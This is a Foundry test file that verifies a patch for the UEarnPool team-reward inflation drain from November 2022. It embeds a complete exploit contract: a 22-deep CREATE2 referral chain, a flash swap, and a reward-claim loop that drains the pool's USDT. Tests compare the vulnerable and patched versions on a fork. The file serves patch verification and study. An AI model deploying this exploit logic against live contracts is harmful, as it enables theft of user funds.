// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the UEarnPool (Nov 2022) team-reward inflation drain.
//
// The fix (patch/fix.diff): claimTeamReward() records the team volume each tier reward
// was paid on as used up for every upline (_teamRewardedAmount), and getUserLevel()
// subtracts it from teamAmount. One stake can then qualify one account below it for a
// tier bonus, not all 20 accounts above it. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/UEarnPool.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-11-UEarnPool_exp --match-path test/UEarnPool_patch.sol -vv

interface IUEarnPool {
    function bindInvitor(address invitor) external;
    function stake(uint256 pid, uint256 amount) external;
    function unStake(uint256 index) external;
    function claimTeamReward(address account) external;
    function getUserLevel(address account) external view returns (uint256);
}

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

IUEarnPool constant POOL = IUEarnPool(0x02D841B976298DCd37ed6cC59f75D9Dd39A3690c);
IPair constant PAIR = IPair(0x7EFaEf62fDdCCa950418312c6C91Aef321375A00);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);

/// The helper from test/UEarnPool_exp.sol (one per referral-chain slot).
contract ClaimRewardHelper {
    function bind(address invitor) external {
        POOL.bindInvitor(invitor);
    }

    function stakeAndClaimReward(uint256 amount) external {
        USDT.approve(address(POOL), type(uint256).max);
        POOL.stake(0, amount);
        POOL.claimTeamReward(address(this));
    }

    function withdraw(address receiver) external {
        USDT.transfer(receiver, USDT.balanceOf(address(this)));
    }
}

/// The DeFiHackLabs attack from test/UEarnPool_exp.sol, moved into its own contract so it
/// can run against both versions (same 22-deep chain, same flash swap, same claim loop).
contract UEarnPoolAttacker {
    address[] public contractList;

    function run() external {
        bytes memory bytecode = type(ClaimRewardHelper).creationCode;
        for (uint256 salt = 0; salt < 22; salt++) {
            address a;
            assembly {
                a := create2(0, add(bytecode, 32), mload(bytecode), salt)
            }
            contractList.push(a);
        }
        ClaimRewardHelper(contractList[0]).bind(tx.origin);
        for (uint256 i = 1; i < 22; i++) {
            ClaimRewardHelper(contractList[i]).bind(contractList[i - 1]);
        }
        PAIR.swap(2_420_000 * 1e18, 0, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        uint256 len = contractList.length;
        USDT.transfer(contractList[len - 1], 2_400_000 * 1e18);
        ClaimRewardHelper(contractList[len - 1]).stakeAndClaimReward(2_400_000 * 1e18);
        for (uint256 i = len - 2; i > 4; i--) {
            USDT.transfer(contractList[i], 20_000 * 1e18);
            if (USDT.balanceOf(address(POOL)) < 143_500 * 1e18) {
                USDT.transfer(address(POOL), 143_500 * 1e18 - USDT.balanceOf(address(POOL)));
            }
            ClaimRewardHelper(contractList[i]).stakeAndClaimReward(20_000 * 1e18);
            ClaimRewardHelper(contractList[i]).withdraw(address(this));
        }
        for (uint256 i = 0; i < 5; i++) {
            ClaimRewardHelper(contractList[i]).withdraw(address(this));
        }
        uint256 borrowAmount = 2_420_000 * 1e18;
        USDT.transfer(address(PAIR), borrowAmount * 10_000 / 9975 + 1000);
    }
}

contract UEarnPoolPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x02d841b976298dcd37ed6cc59f75d9dd39a3690c.hex";
    uint256 constant LEVEL3_REWARD = 162_000 * 1e18;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_120_167);
        vm.label(address(POOL), "UEarnPool");
        vm.label(address(USDT), "USDT");
        vm.label(address(PAIR), "USDT/BUSD pair");
    }

    function _applyPatch() internal {
        vm.etch(address(POOL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched pool is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBefore = USDT.balanceOf(address(POOL));
        UEarnPoolAttacker attacker = new UEarnPoolAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pool USDT before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool USDT after", USDT.balanceOf(address(POOL)), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit", profit, 18);
        assertGt(profit, 16_000 * 1e18, "vulnerable pool should pay out phantom team rewards");
    }

    /// The patched pool: the same attack pays one level-3 bonus, cannot repay the flash
    /// swap, and the whole transaction reverts. The pool keeps every USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = USDT.balanceOf(address(POOL));
        uint256 pairBefore = USDT.balanceOf(address(PAIR));
        UEarnPoolAttacker attacker = new UEarnPoolAttacker();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();
        emit log_named_decimal_uint("patched: pool USDT before", poolBefore, 18);
        emit log_named_decimal_uint("patched: pool USDT after", USDT.balanceOf(address(POOL)), 18);
        assertEq(USDT.balanceOf(address(POOL)), poolBefore, "pool must keep its USDT");
        assertEq(USDT.balanceOf(address(PAIR)), pairBefore, "flash pair untouched");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// The patched pool still pays team rewards on real, distinct team volume:
    /// a leader whose downline staked 2.4M gets the level-3 bonus once; the upline above
    /// cannot claim again on the same 2.4M, but does qualify once its own team adds a
    /// fresh 2.4M stake. Stakes still unlock normally.
    function test_patched_teamRewardPaidOncePerVolume() public {
        _applyPatch();
        address root = makeAddr("root");
        address carol = makeAddr("carol");
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address dave = makeAddr("dave");

        vm.prank(carol);
        POOL.bindInvitor(root);
        vm.prank(alice);
        POOL.bindInvitor(carol);
        vm.prank(bob);
        POOL.bindInvitor(alice);
        vm.prank(dave);
        POOL.bindInvitor(carol);

        _stake(bob, 2_400_000 * 1e18);
        _stake(alice, 20_000 * 1e18);
        assertEq(POOL.getUserLevel(alice), 3, "alice reaches level 3 on bob's 2.4M");

        uint256 aliceBefore = USDT.balanceOf(alice);
        vm.prank(alice);
        POOL.claimTeamReward(alice);
        assertEq(USDT.balanceOf(alice) - aliceBefore, LEVEL3_REWARD, "alice paid 162,000 USDT once");

        // Carol's team volume is the same 2.4M (+ alice's 20k): it already paid alice.
        _stake(carol, 20_000 * 1e18);
        assertEq(POOL.getUserLevel(carol), type(uint256).max, "carol has no fresh team volume");
        uint256 carolBefore = USDT.balanceOf(carol);
        vm.prank(carol);
        POOL.claimTeamReward(carol);
        assertEq(USDT.balanceOf(carol), carolBefore, "no second payout on the same volume");

        // A genuinely new 2.4M stake in carol's team qualifies her.
        _stake(dave, 2_400_000 * 1e18);
        assertEq(POOL.getUserLevel(carol), 3, "fresh volume counts");
        carolBefore = USDT.balanceOf(carol); // dave's stake paid carol an invite reward
        vm.prank(carol);
        POOL.claimTeamReward(carol);
        assertEq(USDT.balanceOf(carol) - carolBefore, LEVEL3_REWARD, "carol paid 162,000 USDT");

        // Staking principal still unlocks after the pool's duration (pid 0 = 7 days).
        vm.warp(block.timestamp + 7 days);
        uint256 bobBefore = USDT.balanceOf(bob);
        vm.prank(bob);
        POOL.unStake(0);
        // amount + 4% reward - 3% fee
        assertEq(USDT.balanceOf(bob) - bobBefore, 2_424_000 * 1e18, "bob unstakes principal + reward - fee");
    }

    function _stake(address who, uint256 amount) internal {
        deal(address(USDT), who, USDT.balanceOf(who) + amount);
        vm.startPrank(who);
        USDT.approve(address(POOL), type(uint256).max);
        POOL.stake(0, amount);
        vm.stopPrank();
    }
}
